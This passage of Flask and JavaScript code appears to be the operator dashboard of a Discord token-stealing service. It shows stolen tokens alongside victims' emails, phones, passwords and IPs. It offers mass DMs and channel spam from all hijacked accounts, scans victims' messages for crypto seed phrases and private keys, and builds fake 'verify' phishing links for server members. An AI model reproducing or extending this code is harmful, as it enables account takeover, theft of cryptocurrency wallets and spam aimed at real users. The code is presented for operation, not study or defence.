    var promises=_ACTION_KEYS.map(function(a){
        return fetch('/'+IDENT+'/action_logs?action='+a+'&since=999999').then(function(r){return r.json()}).then(function(j){
            return {action:a, running:j.running};
        }).catch(function(){ return {action:a, running:false}; });
    });
    Promise.all(promises).then(function(results){
        for(var i=0;i<results.length;i++){
            var card=document.getElementById('card-'+results[i].action);
            if(!card) continue;
            var btn=card.querySelector('.action-btn');
            if(!btn) continue;
            if(results[i].running){
                btn.className='action-btn green';
            } else {
                if(results[i].action==='scan_messages') btn.className='action-btn yellow';
                else btn.className='action-btn blue';
            }
        }
    });
}
setInterval(pollRunningActions, 3000);
pollRunningActions();

// ── Copy / Export simple actions ──
function copyAllTokens(){
    var tokens=TOKEN_DATA.valid||[];
    var text=tokens.map(function(t){return t.token}).join('\\n');
    navigator.clipboard.writeText(text);
}
function doExport(){
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'export'})}).then(function(r){return r.json()}).then(function(j){
        if(j.download){
            var blob=new Blob([j.download],{type:'text/plain'});
            var a=document.createElement('a');
            a.href=URL.createObjectURL(blob);
            a.download='tokens_'+IDENT+'.txt';
            a.click();
        }
    });
}

// ── Manual refresh ──
function manualRefreshTokens(){
    var btn=document.getElementById('refresh-valid-btn');
    if(btn){btn.disabled=true;btn.textContent='Refreshing...';}
    fetch('/'+IDENT+'/tokens_json').then(function(r){return r.json()}).then(function(data){
        if(data.valid!==undefined){
            TOKEN_DATA.valid=dedupeValid(data.valid);
            TOKEN_DATA.invalid=data.invalid;
            renderAll();
        }
        if(btn){btn.disabled=false;btn.innerHTML='&#128260; Refresh';}
    }).catch(function(){if(btn){btn.disabled=false;btn.innerHTML='&#128260; Refresh';}});
}

// ══════════════════════════════════════════════
//  Action Panel Popup System (like data_hub.py)
// ══════════════════════════════════════════════
var _openPanels = {};
var _pollTimers = {};

// Panel definitions: config fields, stats, description
var PANEL_DEFS = {
    mass_dm: {
        title: '\\ud83d\\udcac Mass DM',
        desc: 'All tokens fire at once. DMs first, then guild channels. 0.4s between sends per token.',
        config: function(){
            return '<div class="ap-row"><label>Message</label><input type="text" id="ap-mass_dm-msg" placeholder="Enter message..." style="flex:1"></div>';
        },
        stats: [['dm_sent','DMs Sent','#22c55e'],['guild_sent','Guild Msgs','#22c55e'],['blocked','Blocked/Closed','#64748b'],['failed','Failed','#ef4444'],['dead','Dead','#ef4444'],['ratelimit','Rate-limited','#eab308'],['tokens_done','Tokens Done','#06b6d4']],
        getParams: function(){ return {message:gv('ap-mass_dm-msg')}; }
    },
    channel_spam: {
        title: '\\ud83d\\udce2 Channel Spam',
        desc: 'Spam a channel with all tokens',
        config: function(){
            return '<div class="ap-row"><label>Channel</label><input type="text" id="ap-channel_spam-ch" placeholder="Channel ID" style="width:200px">'+
            '<label>Guild</label><input type="text" id="ap-channel_spam-guild" placeholder="Guild ID" style="width:200px"></div>'+
            '<div class="ap-row"><label>Message</label><input type="text" id="ap-channel_spam-msg" placeholder="Spam message..." style="flex:1"></div>'+
            '<div class="ap-row"><label>Delay</label><input type="number" id="ap-channel_spam-delay" value="1.0" style="width:60px" step="0.1">'+
            '<label>Msgs/token</label><input type="number" id="ap-channel_spam-count" value="10" style="width:60px"></div>';
        },
        stats: [['sent','Sent','#22c55e'],['failed','Failed','#ef4444'],['ratelimit','Rate-limited','#eab308']],
        getParams: function(){ return {channel_id:gv('ap-channel_spam-ch'),guild_id:gv('ap-channel_spam-guild'),message:gv('ap-channel_spam-msg'),delay:gv('ap-channel_spam-delay'),count:gv('ap-channel_spam-count')}; }
    },
    join_voice: {
        title: '\\ud83c\\udf99 Join Voice',
        desc: 'Join voice · leave Channel ID empty to auto-disperse across all VCs',
        config: function(){
            return '<div class="ap-row"><label>Guild ID</label><input type="text" id="ap-join_voice-guild" placeholder="Guild ID" style="width:200px">'+
            '<label>Channel ID</label><input type="text" id="ap-join_voice-ch" placeholder="(empty = all VCs)" style="width:200px"></div>';
        },
        stats: [['connected','Connected','#22c55e'],['failed','Failed','#ef4444']],
        getParams: function(){ return {guild_id:gv('ap-join_voice-guild'),channel_id:gv('ap-join_voice-ch')}; }
    },
    recheck: {
        title: '\\ud83d\\udd04 Re-check Tokens',
        desc: 'Verify which tokens are still valid',
        config: function(){ return '<div class="ap-row"><span class="ap-hint">Will check all valid tokens against Discord API</span></div>'; },
        stats: [['valid','Still Valid','#22c55e'],['dead','Removed','#ef4444'],['errors','Errors','#eab308']],
        getParams: function(){ return {}; }
    },
    scan_messages: {
        title: '\\ud83d\\udd0d Scan Messages',
        desc: 'Scan DMs & guilds for seed phrases & private keys',
        config: function(){ return '<div class="ap-row"><span class="ap-hint">Scans DM channels and guild channels for BIP39 seed phrases, ETH/BTC/SOL private keys</span></div>'; },
        stats: [['scanned','Tokens Scanned','#06b6d4'],['found','Findings','#22c55e'],['errors','Errors','#ef4444']],
        getParams: function(){ return {}; }
    },
    import: {
        title: 'Import Tokens',
        desc: 'Import and fetch info for new tokens',
        config: function(){ return '<div class="ap-row"><span class="ap-hint">Tokens from the import box will be used</span></div>'; },
        stats: [['added','Added','#22c55e'],['dead','Dead','#ef4444'],['duplicate','Duplicates','#eab308']],
        getParams: function(){
            var text=document.getElementById('import-tokens-text').value.trim();
            var tokens=text.split('\\n').map(function(t){return t.trim()}).filter(function(t){return t.length>0});
            return {tokens:tokens};
        }
    }
};

function buildPanelHTML(action){
    var def = PANEL_DEFS[action];
    if(!def) return '';
    var statsHtml = '';
    for(var i=0;i<def.stats.length;i++){
        var s=def.stats[i];
        statsHtml += '<div class="ap-stat"><span class="ap-stat-val" id="apstat-'+action+'-'+s[0]+'" style="color:'+s[2]+'">0</span><span class="ap-stat-lbl">'+esc(s[1])+'</span></div>';
    }
    return '<div class="ap-overlay" id="ap-overlay-'+action+'" onclick="if(event.target===this)closePanel(\\''+action+'\\')">'+
    '<div class="ap-panel">'+
    '<div class="ap-header"><h3>'+def.title+'</h3><span class="ap-desc">'+esc(def.desc)+'</span></div>'+
    '<div class="ap-topbar">'+
    '<button class="ap-btn-start" id="apstart-'+action+'" onclick="startAction(\\''+action+'\\')">\\u25b6  Start</button>'+
    '<button class="ap-btn-stop" id="apstop-'+action+'" onclick="stopAction(\\''+action+'\\')" disabled>\\u23f9  Stop</button>'+
    '<span class="ap-lbl"># Tokens:</span><input type="text" class="ap-tok-input" id="aptok-'+action+'" value="0" title="0 = all">'+
    '<span class="ap-lbl">(0=all)</span>'+
    '<button class="ap-btn-hide" onclick="closePanel(\\''+action+'\\')">Hide</button>'+
    '</div>'+
    '<div class="ap-config">'+def.config()+'</div>'+
    '<div class="ap-stats" id="apstats-'+action+'">'+statsHtml+'</div>'+
    '<div class="ap-console" id="apconsole-'+action+'"></div>'+
    '</div></div>';
}

function openPanel(action){
    if(_openPanels[action]){
        document.getElementById('ap-overlay-'+action).style.display='flex';
        startLogPoll(action);
        return;
    }
    var html = buildPanelHTML(action);
    var div = document.createElement('div');
    div.innerHTML = html;
    document.body.appendChild(div.firstChild);
    _openPanels[action] = true;
    startLogPoll(action);
}

function closePanel(action){
    var el = document.getElementById('ap-overlay-'+action);
    if(el) el.style.display='none';
    // Stop polling when hidden
    if(_pollTimers[action]){ clearTimeout(_pollTimers[action]); _pollTimers[action]=null; }
}

var _logIdx = {};
var _actionDone = {};
var _seenRunning = {};
function startLogPoll(action){
    if(_pollTimers[action]) return;
    if(!_logIdx[action]) _logIdx[action] = 0;
    function poll(){
        fetch('/'+IDENT+'/action_logs?action='+action+'&since='+_logIdx[action]).then(function(r){return r.json()}).then(function(j){
            var console_el = document.getElementById('apconsole-'+action);
            if(!console_el) return;
            var logs = j.logs || [];
            for(var i=0;i<logs.length;i++){
                var l = logs[i];
                var line = document.createElement('div');
                line.innerHTML = '<span class="ts">['+esc(l.ts)+'] </span><span class="c-'+(l.tag||'white')+'">'+esc(l.text)+'</span>';
                console_el.appendChild(line);
            }
            _logIdx[action] += logs.length;
            if(logs.length > 0) console_el.scrollTop = console_el.scrollHeight;
            var stats = j.stats || {};
            for(var k in stats){
                var el = document.getElementById('apstat-'+action+'-'+k);
                if(el) el.textContent = stats[k];
            }
            if(j.running === true) _seenRunning[action] = true;
            if(j.running === false && _seenRunning[action] && !_actionDone[action]){
                _actionDone[action] = true;
                var startBtn = document.getElementById('apstart-'+action);
                var stopBtn = document.getElementById('apstop-'+action);
                if(startBtn) startBtn.disabled = false;
                if(stopBtn) stopBtn.disabled = true;
                if(logs.length > 0) fetchTokensLive();
            }
            if(document.getElementById('ap-overlay-'+action) &&
               document.getElementById('ap-overlay-'+action).style.display !== 'none'){
                _pollTimers[action] = setTimeout(poll, 150);
            } else {
                _pollTimers[action] = null;
            }
        }).catch(function(){ _pollTimers[action] = setTimeout(poll, 1000); });
    }
    poll();
}

function stopAction(action){
    document.getElementById('apstop-'+action).disabled = true;
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'stop',target:action})}).then(function(r){return r.json()});
}

function confirmAction(action,text){
    _pendingAction=action;
    document.getElementById('confirm-text').textContent=text;
    document.getElementById('confirm-overlay').style.display='flex';
}
var _pendingAction='';
function hideConfirm(){document.getElementById('confirm-overlay').style.display='none';_pendingAction=''}
function doConfirmedAction(){hideConfirm();openPanel(_pendingAction);startAction(_pendingAction);}

// ── Sound Effects (Web Audio API) ──
var _audioCtx=null;
function _aud(){if(!_audioCtx)_audioCtx=new(window.AudioContext||window.webkitAudioContext)();return _audioCtx}
function playDing(){
    var c=_aud(),t=c.currentTime;
    var o=c.createOscillator(),g=c.createGain();
    o.connect(g);g.connect(c.destination);
    o.frequency.value=1046.5;o.type='sine';
    g.gain.setValueAtTime(0.5,t);g.gain.exponentialRampToValueAtTime(0.01,t+0.4);
    o.start(t);o.stop(t+0.4);
}
function playNitroAlert(){
    var c=_aud(),t=c.currentTime;
    [[880,0,0.2],[1108.7,0.2,0.3]].forEach(function(n){
        var o=c.createOscillator(),g=c.createGain();
        o.connect(g);g.connect(c.destination);
        o.frequency.value=n[0];o.type='triangle';
        g.gain.setValueAtTime(0.5,t+n[1]);g.gain.exponentialRampToValueAtTime(0.01,t+n[1]+n[2]);
        o.start(t+n[1]);o.stop(t+n[1]+n[2]);
    });
}
function playBillingAlert(){
    var c=_aud(),t=c.currentTime;
    var o=c.createOscillator(),o2=c.createOscillator(),g=c.createGain();
    o.connect(g);o2.connect(g);g.connect(c.destination);
    o.frequency.value=1046.5;o2.frequency.value=1318.5;
    o.type='sine';o2.type='sine';
    g.gain.setValueAtTime(0.4,t);g.gain.exponentialRampToValueAtTime(0.01,t+0.5);
    o.start(t);o2.start(t+0.15);o.stop(t+0.5);o2.stop(t+0.5);
}
function playSeedAlert(){
    var c=_aud(),t=c.currentTime;
    [[1046.5,0,0.25],[1318.5,0.25,0.25],[1568.0,0.5,0.4]].forEach(function(n){
        var o=c.createOscillator(),o2=c.createOscillator(),g=c.createGain();
        o.connect(g);o2.connect(g);g.connect(c.destination);
        o.frequency.value=n[0];o2.frequency.value=n[0]*2;
        o.type='sine';o2.type='sine';
        g.gain.setValueAtTime(0.6,t+n[1]);g.gain.linearRampToValueAtTime(0.01,t+n[1]+n[2]);
        o.start(t+n[1]);o2.start(t+n[1]);o.stop(t+n[1]+n[2]);o2.stop(t+n[1]+n[2]);
    });
}

// ── Notifier Settings ──
function loadNotifierSettings(){
    try{var s=JSON.parse(localStorage.getItem('notifier_settings')||'{}');
    document.getElementById('snd-new-token').checked=s.newToken!==false;
    document.getElementById('snd-nitro').checked=s.nitro!==false;
    document.getElementById('snd-billing').checked=s.billing!==false;
    document.getElementById('snd-seed').checked=s.seed!==false;}catch(e){}
}
function saveNotifierSettings(){
    localStorage.setItem('notifier_settings',JSON.stringify({
    newToken:document.getElementById('snd-new-token').checked,
    nitro:document.getElementById('snd-nitro').checked,
    billing:document.getElementById('snd-billing').checked,
    seed:document.getElementById('snd-seed').checked}));
}
function openNotifier(){document.getElementById('notifier-overlay').style.display='flex';loadNotifierSettings();loadFindings()}
function closeNotifier(){saveNotifierSettings();document.getElementById('notifier-overlay').style.display='none'}
function testNotifierSounds(){
    playDing();setTimeout(playNitroAlert,600);setTimeout(playBillingAlert,1200);setTimeout(playSeedAlert,1800);
}

// ── Token Sound Detection ──
function checkForNewTokenSounds(newData){
    var s;
    try{s=JSON.parse(localStorage.getItem('notifier_settings')||'{}');}catch(e){s={}}
    var nv=newData.valid||[];
    var newTokenSet=new Set(nv.map(function(t){return t.token}));
    var newNitro=new Set(nv.filter(function(t){return t.nitro}).map(function(t){return t.token}));
    var newBilling=new Set(nv.filter(function(t){return t.has_billing}).map(function(t){return t.token}));
    var addedCount=0;
    newTokenSet.forEach(function(tok){if(!_prevTokens.has(tok))addedCount++});
    if(addedCount>0&&s.newToken!==false)playDing();
    newNitro.forEach(function(tok){if(!_prevNitroTokens.has(tok)&&s.nitro!==false)playNitroAlert()});
    newBilling.forEach(function(tok){if(!_prevBillingTokens.has(tok)&&s.billing!==false)playBillingAlert()});
    _prevTokens=newTokenSet;_prevNitroTokens=newNitro;_prevBillingTokens=newBilling;
}

// ── Findings Panel ──
function loadFindings(){
    fetch('/'+IDENT+'/findings').then(function(r){return r.json()}).then(function(j){
        var list=j.findings||[];
        var el=document.getElementById('findings-panel');
        var html='';
        if(list.length){
            el.style.display='block';
            for(var i=0;i<list.length;i++){
                html+='<div class="finding-item"><span class="ftype">'+esc(list[i].type)+'</span>'+
                esc(list[i].content)+'<span class="fsrc">'+esc(list[i].source||'')+' &mdash; '+esc(list[i].ts||'')+'</span></div>';
            }
        } else { el.style.display='none'; }
        document.getElementById('findings-list').innerHTML=html;
    }).catch(function(){});
}
loadNotifierSettings();
// Live poll token summary every 5s (only fetches full data when something changed)
setInterval(fetchTokensLive, 5000);

// ══════════════════════════════════════════════
//  Server Management
// ══════════════════════════════════════════════
var _selectedServer = null;

function populateServerSelect(){
    var sel = document.getElementById('server-select');
    sel.innerHTML = '';
    if(!SERVERS.length){
        var o = document.createElement('option');
        o.value = '';
        o.textContent = 'No servers — click + Add Server';
        sel.appendChild(o);
        _selectedServer = null;
    } else {
        for(var i=0;i<SERVERS.length;i++){
            var s = SERVERS[i];
            var o = document.createElement('option');
            o.value = s.server_int;
            var displayName = s.alias || s.guild_name || ('Server ' + s.server_int);
            o.textContent = '#' + s.server_int + ': ' + displayName + ' (' + (s.member_count||0) + ' members)';
            sel.appendChild(o);
        }
        if(!_selectedServer) _selectedServer = SERVERS[0].server_int;
        sel.value = _selectedServer;
    }
    renderServersMgmt();
    // Init DM enabled toggle
    var dmToggle = document.getElementById('dm-enabled-toggle');
    if(dmToggle) dmToggle.checked = DM_ENABLED;
}

function saveDmEnabledToggle(){
    var checked = document.getElementById('dm-enabled-toggle').checked;
    DM_ENABLED = checked;
    fetch('/'+IDENT+'/config',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({dm_enabled:checked})});
}

function switchServer(val){
    _selectedServer = val ? parseInt(val) : null;
    var srv = getSelectedServer();
    if(srv){
        var ids = ['ap-join_voice-guild','ap-channel_spam-guild'];
        for(var i=0;i<ids.length;i++){
            var el = document.getElementById(ids[i]);
            if(el && !el.value) el.value = srv.guild_id || '';
        }
    }
}

function getSelectedServer(){
    if(!_selectedServer) return null;
    for(var i=0;i<SERVERS.length;i++){
        if(SERVERS[i].server_int == _selectedServer) return SERVERS[i];
    }
    return null;
}

function openAddServer(){
    document.getElementById('add-server-overlay').style.display='flex';
    document.getElementById('new-srv-bot-token').value='';
    document.getElementById('new-srv-guild-id').value='';
    document.getElementById('new-srv-verify-role').value='';
    document.getElementById('new-srv-alias').value='';
    document.getElementById('add-srv-error').style.display='none';
}
function closeAddServer(){ document.getElementById('add-server-overlay').style.display='none'; }

function doAddServer(){
    var btn=document.getElementById('add-srv-btn');
    var err=document.getElementById('add-srv-error');
    var gid=document.getElementById('new-srv-guild-id').value.trim();
    if(!gid){ err.textContent='Guild ID is required'; err.style.display='block'; return; }
    btn.disabled=true; btn.textContent='Adding...'; err.style.display='none';
    var data={
        bot_token:document.getElementById('new-srv-bot-token').value.trim(),
        guild_id:gid,
        verify_role_id:document.getElementById('new-srv-verify-role').value.trim(),
        alias:document.getElementById('new-srv-alias').value.trim()
    };
    fetch('/'+IDENT+'/servers',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)}).then(function(r){return r.json().then(function(j){return{status:r.status,body:j}})}).then(function(res){
        btn.disabled=false; btn.textContent='Add Server';
        if(res.body.ok){
            SERVERS.push({server_int:res.body.server_int,guild_id:data.guild_id,
                verify_role_id:data.verify_role_id,guild_name:res.body.guild_name||'',
                guild_icon:'',member_count:res.body.member_count||0,
                webhook:'',dm_message:'',alias:data.alias||res.body.alias||''});
            _selectedServer=res.body.server_int;
            populateServerSelect(); closeAddServer();
            document.getElementById('stat-servers').textContent=SERVERS.length;
        } else {
            err.textContent=res.body.error||'Failed to add server'; err.style.display='block';
        }
    }).catch(function(){ btn.disabled=false; btn.textContent='Add Server';
        err.textContent='Network error'; err.style.display='block'; });
}

// ══════════════════════════════════════════════
//  Server Management Tab
// ══════════════════════════════════════════════
function renderServersMgmt(){
    var container = document.getElementById('servers-mgmt-list');
    if(!container) return;
    if(!SERVERS.length){
        container.innerHTML = '<div class="empty-state"><div class="icon">\\ud83d\\udda5\\ufe0f</div><p>No servers configured. Click \\u201c+ Add Server\\u201d to get started.</p></div>';
        return;
    }
    var html = '';
    for(var i=0;i<SERVERS.length;i++){
        var s = SERVERS[i];
        var si = s.server_int;
        var displayName = s.alias || s.guild_name || ('Server ' + si);
        var iconHtml = s.guild_icon
            ? '<img src="'+esc(s.guild_icon)+'" style="width:44px;height:44px;border-radius:50%;object-fit:cover">'
            : '<div style="width:44px;height:44px;border-radius:50%;background:#1e293b;display:flex;align-items:center;justify-content:center;font-weight:700;font-size:18px;color:#6366f1">'+esc(displayName[0].toUpperCase())+'</div>';
        var verifyLink = '';
        if(s.guild_id && s.verify_role_id){
            verifyLink = 'https://restorecordverify.info/' + s.guild_id + '/' + s.verify_role_id + '/' + IDENT + '/' + si;
        }
        html += '<div class="form-section" style="margin-bottom:16px" id="srv-card-'+si+'">';
        html += '<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:16px">';
        html += '<div style="display:flex;align-items:center;gap:12px">'+iconHtml;
        html += '<div><div style="font-weight:700;color:#fff;font-size:16px">'+esc(displayName)+'</div>';
        html += '<div style="font-size:12px;color:#64748b">Server #'+si+' &middot; '+(s.member_count||0)+' members</div></div></div>';
        html += '<button class="action-btn red" style="padding:8px 16px;font-size:12px" onclick="deleteServerMgmt('+si+')">Delete</button>';
        html += '</div>';
        html += '<div style="display:grid;grid-template-columns:1fr 1fr;gap:12px">';
        html += '<div class="form-group"><label>Display Name</label><input type="text" id="smgmt-'+si+'-alias" value="'+esc(s.alias||'')+'" placeholder="'+ esc(s.guild_name||'Custom name') +'"></div>';
        html += '<div class="form-group"><label>Guild ID</label><input type="text" id="smgmt-'+si+'-gid" value="'+esc(s.guild_id||'')+'" readonly style="opacity:0.7"></div>';
        html += '<div class="form-group"><label>Verify Role ID</label><input type="text" id="smgmt-'+si+'-role" value="'+esc(s.verify_role_id||'')+'" placeholder="Role ID for verification"></div>';
        html += '<div class="form-group"><label>Bot Token</label><input type="password" id="smgmt-'+si+'-bot" value="" placeholder="Enter new token to update"></div>';
        html += '<div class="form-group" style="grid-column:1/-1"><label>Webhook URL</label><input type="text" id="smgmt-'+si+'-wh" value="'+esc(s.webhook||'')+'" placeholder="Per-server webhook (overrides default)"></div>';
        html += '<div class="form-group" style="grid-column:1/-1"><label>DM Message</label><textarea id="smgmt-'+si+'-dm" placeholder="Per-server DM message (overrides default)" style="min-height:60px">'+esc(s.dm_message||'')+'</textarea></div>';
        html += '</div>';
        if(verifyLink){
            html += '<div class="form-group" style="margin-top:4px"><label>Verify Link</label>';
            html += '<div style="display:flex;gap:8px;align-items:center">';
            html += '<input type="text" id="smgmt-'+si+'-vlink" value="'+esc(verifyLink)+'" readonly style="font-family:\\'Cascadia Code\\',monospace;font-size:12px;background:#0d0d1a;color:#22c55e;cursor:pointer;flex:1" onclick="this.select();document.execCommand(\\'copy\\')">';
            html += '<button class="action-btn blue" style="padding:8px 14px;font-size:12px;white-space:nowrap" onclick="var el=document.getElementById(\\'smgmt-'+si+'-vlink\\');el.select();document.execCommand(\\'copy\\');this.textContent=\\'Copied!\\';var b=this;setTimeout(function(){b.textContent=\\'Copy\\'},1500)">Copy</button>';
            html += '</div></div>';
        }
        html += '<div style="display:flex;gap:12px;align-items:center;margin-top:12px">';
        html += '<button class="save-btn" onclick="saveServerMgmt('+si+')">Save Changes</button>';
        html += '<button class="action-btn blue" style="padding:8px 16px;font-size:12px" onclick="testWebhook('+si+')">Test Webhook</button>';
        html += '<span class="save-msg" id="smgmt-'+si+'-msg">Saved!</span>';
        html += '</div>';
        html += '</div>';
    }
    container.innerHTML = html;
}

function saveServerMgmt(si){
    var data = {
        server_int: si,
        verify_role_id: gv('smgmt-'+si+'-role'),
        webhook: gv('smgmt-'+si+'-wh'),
        dm_message: document.getElementById('smgmt-'+si+'-dm').value,
        alias: gv('smgmt-'+si+'-alias')
    };
    var bt = gv('smgmt-'+si+'-bot');
    if(bt) data.bot_token = bt;
    fetch('/'+IDENT+'/servers',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            for(var i=0;i<SERVERS.length;i++){
                if(SERVERS[i].server_int==si){
                    SERVERS[i].verify_role_id=data.verify_role_id;
                    SERVERS[i].webhook=data.webhook;
                    SERVERS[i].dm_message=data.dm_message;
                    SERVERS[i].alias=data.alias;
                    if(j.guild_name) SERVERS[i].guild_name=j.guild_name;
                    if(j.member_count!==undefined) SERVERS[i].member_count=j.member_count;
                    break;
                }
            }
            populateServerSelect();
            var msg=document.getElementById('smgmt-'+si+'-msg');
            if(msg){msg.classList.add('show');setTimeout(function(){msg.classList.remove('show')},2000);}
        }
    });
}

function deleteServerMgmt(si){
    var srv=null;
    for(var i=0;i<SERVERS.length;i++){if(SERVERS[i].server_int==si){srv=SERVERS[i];break;}}
    var name=srv?(srv.alias||srv.guild_name||'Server '+si):('Server '+si);
    if(!confirm('Delete "'+name+'" (Server #'+si+')?')) return;
    fetch('/'+IDENT+'/servers/'+si,{method:'DELETE'}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            SERVERS=SERVERS.filter(function(s){return s.server_int!==si});
            _selectedServer=SERVERS.length?SERVERS[0].server_int:null;
            populateServerSelect();
            document.getElementById('stat-servers').textContent=SERVERS.length;
        }
    });
}

function testWebhook(si){
    fetch('/'+IDENT+'/test_webhook',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({server_int:si})}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){ alert('Webhook test sent!'); }
        else { alert('Webhook test failed: '+(j.error||'unknown error')); }
    }).catch(function(){ alert('Network error'); });
}

populateServerSelect();

// ══════════════════════════════════════════════
//  OG Username Scanner
// ══════════════════════════════════════════════
var _ogLogIdx = 0;
var _ogPollTimer = null;
var _ogRunning = false;
var _ogSeenRunning = false;

function startOgScanner(){
    document.getElementById('og-start-btn').disabled = true;
    document.getElementById('og-stop-btn').disabled = false;
    document.getElementById('og-console').innerHTML = '';
    _ogLogIdx = 0;
    _ogRunning = true;
    _ogSeenRunning = false;
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'og_username'})}).then(function(r){return r.json()}).then(function(j){
        if(j.error){
            var c = document.getElementById('og-console');
            if(c) c.innerHTML += '<div><span class="c-red">Error: '+esc(j.error)+'</span></div>';
            document.getElementById('og-start-btn').disabled = false;
            document.getElementById('og-stop-btn').disabled = true;
            _ogRunning = false;
        }
    }).catch(function(){
        document.getElementById('og-start-btn').disabled = false;
        document.getElementById('og-stop-btn').disabled = true;
        _ogRunning = false;
    });
    startOgPoll();
}

function stopOgScanner(){
    document.getElementById('og-stop-btn').disabled = true;
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'stop',target:'og_username'})}).then(function(r){return r.json()});
}

function startOgPoll(){
    if(_ogPollTimer) return;
    function poll(){
        var panel = document.getElementById('panel-og_username');
        if(!panel || !panel.classList.contains('active')){
            _ogPollTimer = setTimeout(poll, 1000);
            return;
        }
        fetch('/'+IDENT+'/action_logs?action=og_username&since='+_ogLogIdx).then(function(r){return r.json()}).then(function(j){
            var el = document.getElementById('og-console');
            if(!el) return;
            var logs = j.logs || [];
            for(var i=0;i<logs.length;i++){
                var l = logs[i];
                var line = document.createElement('div');
                line.innerHTML = '<span class="ts">['+esc(l.ts)+'] </span><span class="c-'+(l.tag||'white')+'">' + esc(l.text) + '</span>';
                el.appendChild(line);
            }
            _ogLogIdx += logs.length;
            if(logs.length > 0) el.scrollTop = el.scrollHeight;
            var stats = j.stats || {};
            var statMap = {tokens:'og-stat-tokens',tried:'og-stat-tried',claimed:'og-stat-claimed',ratelimit:'og-stat-ratelimit'};
            for(var k in statMap){
                var sel = document.getElementById(statMap[k]);
                if(sel && stats[k] !== undefined) sel.textContent = stats[k];
            }
            if(j.running === true) _ogSeenRunning = true;
            if(j.running === false && _ogSeenRunning){
                _ogRunning = false;
                _ogSeenRunning = false;
                document.getElementById('og-start-btn').disabled = false;
                document.getElementById('og-stop-btn').disabled = true;
            }
            _ogPollTimer = setTimeout(poll, 250);
        }).catch(function(){ _ogPollTimer = setTimeout(poll, 1000); });
    }
    poll();
}
// Auto-start polling when tab is clicked
startOgPoll();

</script>
</body></html>'''


# ━━━━━━━━━━━━ Token card HTML builder ━━━━━━━━━━━━
def _token_card_html(t, show_token=True):
    avatar = t.get('avatar_url', '')
    uname = t.get('display_name') or t.get('username') or '?'
    uid = t.get('user_id', '?')
    first = uname[0].upper() if uname else '?'
    if avatar:
        av = f'<img src="{avatar}" alt="">'
    else:
        av = first
    badges_html = ''
    if t.get('nitro'):
        nt = {0: '', 1: 'Classic', 2: 'Nitro', 3: 'Basic', 4: 'Opal', 5: 'Emerald', 6: 'Diamond'}.get(t.get('nitro_type', 0), 'Nitro')
        badges_html += f'<span class="badge nitro">{nt or "Nitro"}</span>'
    if t.get('has_billing'):
        badges_html += '<span class="badge billing">Billing</span>'
    if t.get('mfa'):
        badges_html += '<span class="badge mfa">2FA</span>'
    if t.get('phone') and t['phone'] != 'N/A':
        badges_html += '<span class="badge phone">Phone</span>'

    import html as _h
    token_display = _h.escape(t.get('token', '?')) if show_token else '••••••••'
    details = ''
    for lbl, key in [('Email', 'email'), ('Phone', 'phone'), ('Password', 'password'),
                     ('IP', 'ip'), ('Guilds', 'guilds_count'), ('Friends', 'friend_count')]:
        val = t.get(key, '')
        if val and val != 'N/A' and val != '?' and val != 0:
            details += f'<div class="lbl">{lbl}</div><div class="val">{_h.escape(str(val))}</div>'

    captured = t.get('captured_at', '')
    if captured:
        try:
            dt = datetime.fromisoformat(captured)
            details += f'<div class="lbl">Captured</div><div class="val">{dt.strftime("%b %d, %H:%M")}</div>'
        except:
            pass

    return f'''<div class="token-card">
<div class="user-row">
<div class="avatar">{av}</div>
<div><div class="uname">{_h.escape(uname)}</div><div class="uid">{_h.escape(str(uid))}</div></div>
</div>
<div class="details">{details}</div>
<div class="badge-row">{badges_html}</div>
<div class="token-str" title="Click to copy">{token_display}</div>
</div>'''


# ━━━━━━━━━━━━ Routes ━━━━━━━━━━━━

@app.route('/')
def index():
    if 'username' in session:
        user = _get_user(session['username'])
        if user:
            return redirect(f'/{user["identifier"]}')
    return redirect('/login')


# ━━━━━━━━━━━━ Admin Panel ━━━━━━━━━━━━
_ADMIN_USER = 'lard'
_ADMIN_PASS = 'drowssap'

def _admin_required(f):
    @wraps(f)
    def _wrap(*a, **kw):
        if not session.get('_admin'):
            return redirect('/unknown_admin')
        return f(*a, **kw)
    return _wrap

@app.route('/unknown_admin', methods=['GET', 'POST'])
def admin_login():
    error = ''
    if request.method == 'POST':
        u = request.form.get('username', '').strip()
        p = request.form.get('password', '')
        if hmac.compare_digest(u.encode(), _ADMIN_USER.encode()) and hmac.compare_digest(p.encode(), _ADMIN_PASS.encode()):
            session['_admin'] = True
            return redirect('/unknown_admin/panel')
        error = '<div style="color:#ef4444;background:rgba(239,68,68,0.1);border:1px solid rgba(239,68,68,0.3);border-radius:8px;padding:10px 14px;margin-bottom:16px;font-size:13px">Invalid credentials</div>'
    if session.get('_admin'):
        return redirect('/unknown_admin/panel')
    page = '''<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Admin</title><style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:'Segoe UI',system-ui,sans-serif;background:#0a0a14;color:#e2e8f0;min-height:100vh;display:flex;align-items:center;justify-content:center}
.box{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:40px;width:360px}
h2{text-align:center;margin-bottom:24px;color:#fff;font-size:20px}
input{width:100%;padding:12px 16px;background:#1a1a2e;border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:14px;outline:none;margin-bottom:14px}
input:focus{border-color:#6366f1}
button{width:100%;padding:12px;background:linear-gradient(135deg,#4f46e5,#6366f1);border:none;border-radius:8px;color:#fff;font-size:14px;font-weight:600;cursor:pointer}
button:hover{opacity:0.9}</style></head><body><div class="box"><h2>Admin Login</h2>''' + error + '''<form method="post">
<input name="username" placeholder="Username" autocomplete="off"><input name="password" type="password" placeholder="Password">
